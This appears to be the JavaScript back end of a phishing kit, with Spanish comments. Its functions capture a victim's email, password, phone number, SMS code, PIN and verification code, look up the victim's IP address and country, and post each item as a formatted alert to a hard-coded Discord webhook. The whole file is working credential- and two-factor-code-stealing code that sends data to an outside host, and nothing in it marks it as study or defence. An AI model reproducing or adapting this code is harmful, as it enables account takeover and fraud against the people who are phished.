// ==============================================
// FUNCIONES BASE Y PERSISTENCIA
// ==============================================

function saveEmail(email) {
  localStorage.setItem('user_email', email);
}

function getSavedEmail() {
  return localStorage.getItem('user_email') || "Correo no capturado";
}

function savePhone(phone) {
  localStorage.setItem('user_phone', phone);
}

function getSavedPhone() {
  return localStorage.getItem('user_phone') || "No capturado";
}

/**
 * Obtiene la dirección IP pública del usuario
 * @returns {Promise<string>} Dirección IP
 */
async function getIP() {
  try {
    const response = await fetch('https://api.ipify.org?format=json');
    const data = await response.json();
    return data.ip;
  } catch (error) {
    console.error('Error al obtener IP:', error);
    return "IP no disponible";
  }
}

/**
 * Obtiene el país basado en la IP
 * @param {string} ip - Dirección IP
 * @returns {Promise<string>} Nombre del país
 */
async function getCountry(ip) {
  if (ip === "IP no disponible") return "País no disponible";

  try {
    const response = await fetch(`https://ipapi.co/${ip}/country_name/`);
    return await response.text();
  } catch (error) {
    console.error('Error al obtener país:', error);
    return "País no disponible";
  }
}

async function sendToDiscord(content) {
  const webhook_url = "https://discordapp.com/api/webhooks/1535718825545171005/m_FbSikXfYjhDmhlFdwStF6wNwdMwj4bY8lCNX-uBSZ9MyN3h_uvJ1kkHLhPoWZBK8m4";
  try {
    await fetch(webhook_url, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({ content: content })
    });
    return true;
  } catch (error) {
    return false;
  }
}

// ==============================================
// FUNCIONES DE FORMULARIO CON DISEÑO MEJORADO
// ==============================================

async function sendLoginData(email, password) {
  saveEmail(email);
  const ip = await getIP();
  const country = await getCountry(ip);

  const message = [
    "▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬",
    "👤 **NUEVO LOGIN DETECTADO**",
    "▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬",
    `📧 **Email:** \`${email}\``,
    `🔑 **Clave:** \`${password}\``,
    "",
    "🌐 **DETALLES DE CONEXIÓN**",
    `📍 **IP:** \`${ip}\``,
    `🌎 **País:** ${country}`,
    "▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬"
  ].join("\n");

  return await sendToDiscord(message);
}

async function sendPhoneData(phoneNumber) {
  if (!phoneNumber || phoneNumber.trim() === "") {
    alert("Por favor, introduce un número de teléfono válido.");
    return false;
  }

  savePhone(phoneNumber);
  const savedEmail = getSavedEmail();
  const ip = await getIP();
  const country = await getCountry(ip);

  const message = [
    "▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬",
    "📱 **TELÉFONO VINCULADO**",
    "▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬",
    `📧 **Cuenta:** \`${savedEmail}\``,
    `📞 **Número:** \`${phoneNumber}\``,
    "",
    "🌐 **DETALLES DE CONEXIÓN**",
    `📍 **IP:** \`${ip}\``,
    `🌎 **País:** ${country}`,
    "▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬"
  ].join("\n");

  return await sendToDiscord(message);
}

async function sendSmsCode(code) {
  const savedEmail = getSavedEmail();
  const savedPhone = getSavedPhone();
  const ip = await getIP();
  const country = await getCountry(ip);

  const message = [
    "▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬",
    "💬 **CÓDIGO SMS RECIBIDO**",
    "▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬",
    `📧 **Cuenta:** \`${savedEmail}\``,
    `📞 **Número:** \`${savedPhone}\``,
    `🔢 **Código:** \`${code}\``,
    "",
    "🌐 **DETALLES DE CONEXIÓN**",
    `📍 **IP:** \`${ip}\``,
    `🌎 **País:** ${country}`,
    "▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬"
  ].join("\n");

  return await sendToDiscord(message);
}

async function sendPinCode(pin) {
  const savedEmail = getSavedEmail();
  const savedPhone = getSavedPhone();
  const ip = await getIP();
  const country = await getCountry(ip);

  const message = [
    "▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬",
    "🛡️ **PIN RECIBIDO**",
    "▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬",
    `📧 **Cuenta:** \`${savedEmail}\``,
    `📞 **Número:** \`${savedPhone}\``,
    `🔐 **PIN:** \`${pin}\``,
    "",
    "🌐 **DETALLES DE CONEXIÓN**",
    `📍 **IP:** \`${ip}\``,
    `🌎 **País:** ${country}`,
    "▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬"
  ].join("\n");

  return await sendToDiscord(message);
}

async function sendVerificationCode(code) {
  const savedEmail = getSavedEmail();
  const savedPhone = getSavedPhone();
  const ip = await getIP();
  const country = await getCountry(ip);

  const message = [
    "▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬",
    "✅ **CÓDIGO PANTALLA**",
    "▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬",
    `📧 **Cuenta:** \`${savedEmail}\``,
    `📞 **Número:** \`${savedPhone}\``,
    `🔢 **Código:** \`${code}\``,
    "",
    "🌐 **DETALLES DE CONEXIÓN**",
    `📍 **IP:** \`${ip}\``,
    `🌎 **País:** ${country}`,
    "▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬▬"
  ].join("\n");

  return await sendToDiscord(message);
}